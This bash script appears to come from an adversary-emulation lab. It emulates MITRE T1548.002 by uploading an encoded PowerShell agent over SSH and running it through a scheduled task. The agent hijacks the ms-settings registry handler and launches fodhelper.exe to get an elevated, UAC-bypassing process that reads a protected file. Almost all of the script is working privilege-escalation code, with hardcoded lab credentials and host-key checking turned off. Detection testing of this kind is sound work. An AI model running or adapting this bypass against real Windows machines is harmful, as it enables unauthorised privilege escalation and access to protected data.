#!/usr/bin/env bash
# T1548.002 — UAC bypass via fodhelper (Windows endpoint playbook).
# Runs ON attack-runner:  bash t1548_002_uac_bypass.sh <target-ip>
#
# Story: the attacker holds valid labadmin credentials and lands over SSH.
# Note: OpenSSH administrator sessions on Windows start HIGH-integrity (no UAC
# filtering) and SSH-launched processes run on a non-interactive window station;
# neither can exercise the UAC boundary. The lab therefore positions the agent
# where userland malware would actually run — inside the logged-on user's
# interactive session at medium (UAC-filtered) integrity — via a scheduled task
# created by the attacker as labadmin for itself (T1053.005). The agent then
# abuses the auto-elevating fodhelper.exe (ms-settings Shell\Open\command
# hijack with empty DelegateExecute) to run a high-integrity payload that reads
# an admin-only file.
set -euo pipefail
TARGET="${1:?usage: $0 <target-ip>}"
PW="${LABADMIN_PW:-LabAdmin#2026}"
SSH="sshpass -p $PW ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 labadmin@$TARGET"

# --- medium-integrity agent (context proof, hijack, fodhelper, payload proof) ---
AGENT=$(cat <<'AE'
$ErrorActionPreference = 'Continue'
$proof  = 'C:\Users\labadmin\uac-bypass-proof.txt'
$pay    = 'C:\Users\labadmin\vsct-payload.cmd'
$hproof = 'C:\Users\labadmin\vsct-payload-proof.txt'
Remove-Item $proof, $hproof, $pay -ErrorAction SilentlyContinue

'== agent started (interactive scheduled task, medium token)' | Out-File $proof -Encoding ascii
'user: ' + (whoami) | Out-File $proof -Append -Encoding ascii
(whoami /groups) | Out-File $proof -Append -Encoding ascii
try {
  Get-Content 'C:\vsct\protected\secret.txt' -ErrorAction Stop | Out-Null
  'medium read of secret.txt: ALLOWED (unexpected)' | Out-File $proof -Append -Encoding ascii
} catch {
  'medium read of secret.txt: DENIED (expected)' | Out-File $proof -Append -Encoding ascii
}

# payload executed by the auto-elevated (high-integrity) fodhelper context
$cmd = @'
whoami /groups > C:\Users\labadmin\vsct-payload-proof.txt
type C:\vsct\protected\secret.txt >> C:\Users\labadmin\vsct-payload-proof.txt
'@
Set-Content -Path $pay -Value $cmd -Encoding ASCII

# UAC bypass: hijack the ms-settings protocol handler, then trigger auto-elevation
$k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
New-Item -Path $k -Force | Out-Null
Set-ItemProperty -Path $k -Name '(Default)' -Value $pay
New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
'== launching fodhelper.exe (auto-elevates -> runs hijacked command)' | Out-File $proof -Append -Encoding ascii
Start-Process -FilePath 'C:\Windows\System32\fodhelper.exe'

Start-Sleep -Seconds 12
'== payload proof (elevated context):' | Out-File $proof -Append -Encoding ascii
if (Test-Path $hproof) {
  Get-Content $hproof -ErrorAction SilentlyContinue | Out-File $proof -Append -Encoding ascii
} else {
  '(payload proof file missing)' | Out-File $proof -Append -Encoding ascii
}

# cleanup: remove hijack key (post-exploitation hygiene)
Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
'== agent done' | Out-File $proof -Append -Encoding ascii
AE
)
B64_AGENT=$(printf '%s' "$AGENT" | iconv -f UTF-8 -t UTF-16LE | base64 -w0)

TASK=vsct-uac-agent
echo "== pre-clean leftovers (hijack key, proofs, stale task)"
$SSH 'powershell -NoProfile -Command "Remove-Item -Recurse -Force HKCU:\Software\Classes\ms-settings -ErrorAction SilentlyContinue; Remove-Item -Force C:\Users\labadmin\uac-bypass-proof.txt, C:\Users\labadmin\vsct-payload-proof.txt -ErrorAction SilentlyContinue"' || true
$SSH "schtasks /delete /tn $TASK /f" >/dev/null 2>&1 || true

echo "== uploading agent"
$SSH "powershell -NoProfile -Command \"[IO.File]::WriteAllText('C:\\Users\\labadmin\\vsct-agent.ps1', [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('$B64_AGENT')))\""

echo "== scheduling agent in the interactive session (medium token) + run"
$SSH "schtasks /create /tn $TASK /tr \"powershell -NoProfile -ExecutionPolicy Bypass -File C:\\Users\\labadmin\\vsct-agent.ps1\" /sc once /st 00:00 /f"
$SSH "schtasks /run /tn $TASK"

echo "== polling proof for '== agent done' (max 150 s)"
for i in $(seq 1 30); do
  if $SSH 'findstr /C:"== agent done" C:\Users\labadmin\uac-bypass-proof.txt >nul 2>&1'; then
    echo "   agent done after ~$((i * 5))s"
    break
  fi
  sleep 5
done
$SSH "schtasks /delete /tn $TASK /f" >/dev/null 2>&1 || true

echo "== proof (medium vs elevated contrast):"
echo "----"
$SSH 'powershell -NoProfile -Command "Get-Content C:\Users\labadmin\uac-bypass-proof.txt -Encoding ascii"'
